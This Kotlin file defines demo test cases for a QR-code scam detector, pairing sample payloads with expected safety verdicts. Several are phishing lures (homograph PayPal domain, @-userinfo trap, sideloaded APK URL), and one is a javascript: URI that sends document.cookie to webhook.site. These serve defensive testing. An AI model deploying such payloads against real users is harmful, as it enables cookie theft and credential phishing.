package com.example.data

import com.example.detection.QrAuthVerifier
import com.example.detection.QrShieldJwkSet
import com.example.detection.Verdict

data class DemoPayloadCase(
    val id: String,
    val title: String,
    val subtitle: String,
    val expectedTier: Verdict,
    val payload: String,
    val detectedCodeCount: Int = 1,
    val isStickerSimulation: Boolean = false,
    val demoSignedIssuerHost: String? = null,
    val demoSignedJwkSet: QrShieldJwkSet? = null,
)

/**
 * Isolated synthetic demo cases ONLY accessible via Demo Lab (marked isDemo = true in DB).
 * Production scanning path NEVER receives demo bypasses or hardcoded synthetic matches.
 */
object DemoPayloads {

    private val demoSignedCase: DemoPayloadCase by lazy {
        val kid = "demo-ed25519-2026"
        val (priv, jwk) = QrAuthVerifier.generateIssuerKeyPair(kid = kid, validDays = 30L)
        val raw = "https://developer.android.com/privacy-and-security/security-best-practices"
        val signedUrl = QrAuthVerifier.signUrl(rawUrl = raw, kid = kid, privateKey32 = priv)
        val keySet = QrShieldJwkSet(issuer = "developer.android.com", keys = listOf(jwk))
        DemoPayloadCase(
            id = "demo_signed_n12",
            title = "[DEMO] Issuer-Signed QR (N12)",
            subtitle = "Valid Ed25519 #qrs=v1 signature bound to developer.android.com",
            expectedTier = Verdict.SAFE,
            payload = signedUrl,
            demoSignedIssuerHost = "developer.android.com",
            demoSignedJwkSet = keySet,
        )
    }

    val cases: List<DemoPayloadCase> by lazy {
        listOf(
            DemoPayloadCase(
                id = "safe_wiki",
                title = "[DEMO] Wikipedia QR Article",
                subtitle = "Trusted Tranco domain, clean HTTPS (Unsigned A0)",
                expectedTier = Verdict.SAFE,
                payload = "https://en.wikipedia.org/wiki/QR_code",
            ),
            demoSignedCase,
            DemoPayloadCase(
                id = "risky_shortener",
                title = "[DEMO] Opaque URL Shortener",
                subtitle = "Conceals final destination before tap",
                expectedTier = Verdict.RISKY,
                payload = "https://bit.ly/3xVerifyParcel82",
            ),
            DemoPayloadCase(
                id = "risky_wifi",
                title = "[DEMO] Open Wi-Fi Configuration",
                subtitle = "Unencrypted SSID mimicking portal guest Wi-Fi",
                expectedTier = Verdict.RISKY,
                payload = "WIFI:T:nopass;S:Chase_Free_Guest_WiFi;H:false;;",
            ),
            DemoPayloadCase(
                id = "risky_http_login",
                title = "[DEMO] Plaintext HTTP Portal",
                subtitle = "Cleartext http:// with /auth/login path",
                expectedTier = Verdict.RISKY,
                payload = "http://portal-notices.example.com/auth/login",
            ),
            DemoPayloadCase(
                id = "mal_homograph",
                title = "[DEMO] Cyrillic Homograph Spoof",
                subtitle = "Mixes Cyrillic 'а' (U+0430) in pаypal",
                expectedTier = Verdict.HIGHLY_MALICIOUS,
                payload = "https://p\u0430ypal-verify.xyz/login/confirm-pin",
            ),
            DemoPayloadCase(
                id = "mal_apk",
                title = "[DEMO] Drive-By APK Sideload",
                subtitle = "Raw IP host serving direct .apk executable",
                expectedTier = Verdict.HIGHLY_MALICIOUS,
                payload = "http://198.51.100.42:8080/update/SecurityPatch.apk",
            ),
            DemoPayloadCase(
                id = "mal_userinfo",
                title = "[DEMO] @ Userinfo Credential Trap",
                subtitle = "Redirects browser to evil host after '@'",
                expectedTier = Verdict.HIGHLY_MALICIOUS,
                payload = "https://paypal.com@login-verify-session.top/oauth/token?otp=1234",
            ),
            DemoPayloadCase(
                id = "mal_js",
                title = "[DEMO] Executable JavaScript URI",
                subtitle = "Dangerous javascript: scheme inside QR",
                expectedTier = Verdict.HIGHLY_MALICIOUS,
                payload = "javascript:fetch('https://webhook.site/exfil?c='+document.cookie)",
            ),
            DemoPayloadCase(
                id = "mal_inception",
                title = "[DEMO] Multi-QR Sticker Tamper",
                subtitle = "2 QR symbols detected + sticker overlay flag",
                expectedTier = Verdict.HIGHLY_MALICIOUS,
                payload = "https://chase.account-unlock-urgent.tk/verify.php",
                detectedCodeCount = 2,
                isStickerSimulation = true,
            ),
        )
    }
}
